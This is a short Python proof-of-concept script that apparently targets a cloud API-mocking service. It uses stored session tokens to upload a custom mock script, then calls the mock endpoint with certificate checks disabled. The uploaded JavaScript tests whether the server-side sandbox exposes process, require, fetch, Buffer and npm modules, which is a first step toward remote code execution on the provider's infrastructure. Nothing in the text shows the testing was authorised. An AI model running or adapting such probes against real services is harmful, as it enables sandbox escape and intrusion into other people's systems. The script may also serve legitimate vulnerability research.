import json, ssl, urllib.request, urllib.error
BASE="https://api.eu.apidog.com"
TOK=open('/root/i85633/tok').read().strip(); DEV="e29ac6b9d69c"; TEAM=19780
PID=int(open('/root/i85633/pid').read()); APIID=int(open('/root/i85633/apiid').read())
MT=open('/root/i85633/mocktok').read().strip()
def call(method,path,body=None):
    H={'Authorization':TOK,'X-Device-Id':DEV,'X-Client-Version':'2.8.57','X-Client-Mode':'WEB','Origin':'https://app.eu.apidog.com','Accept':'application/json','Content-Type':'application/json','User-Agent':'Mozilla/5.0','X-Team-Id':str(TEAM),'X-Project-Id':str(PID)}
    data=json.dumps(body).encode() if body is not None else None
    r=urllib.request.Request(BASE+path,data=data,method=method,headers=H)
    try:
        x=urllib.request.urlopen(r,timeout=30); return x.status,x.read().decode('utf-8','replace')
    except urllib.error.HTTPError as e: return e.code,e.read().decode('utf-8','replace')
    except Exception as e: return -1,repr(e)
def hit(u):
    ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
    r=urllib.request.Request(u,headers={'User-Agent':'Mozilla/5.0','Accept':'*/*'})
    try:
        x=urllib.request.urlopen(r,timeout=25,context=ctx); return x.status,x.read().decode('utf-8','replace')
    except urllib.error.HTTPError as e: return e.code,e.read().decode('utf-8','replace')
    except Exception as e: return -1,repr(e)
poc = """
var out={ poc:'I85633_EU_EXEC', hasProcess:(typeof process), hasRequire:(typeof require), hasGlobal:(typeof globalThis), hasFetch:(typeof fetch), hasBuffer:(typeof Buffer) };
out.lodash = (function(){try{return require('lodash').VERSION}catch(e){return 'blocked:'+e.message}})();
$$.mockResponse.setCode(201);
$$.mockResponse.setBody(JSON.stringify(out));
"""
s,b=call('PUT','/api/v1/api-details/%d'%APIID,{'mockScript':{'enable':True,'value':poc}})
print('PUT value',s,b[:120].replace('\n',' '))
s,b=call('GET','/api/v1/api-details/%d'%APIID)
d=json.loads(b)['data']; print('stored mockScript=',json.dumps(d.get('mockScript'))[:250])
u="https://mock.eu.apidog.com/m1/%d-0-default/probe?apidogToken=%s"%(PID,MT)
print('HIT',hit(u))
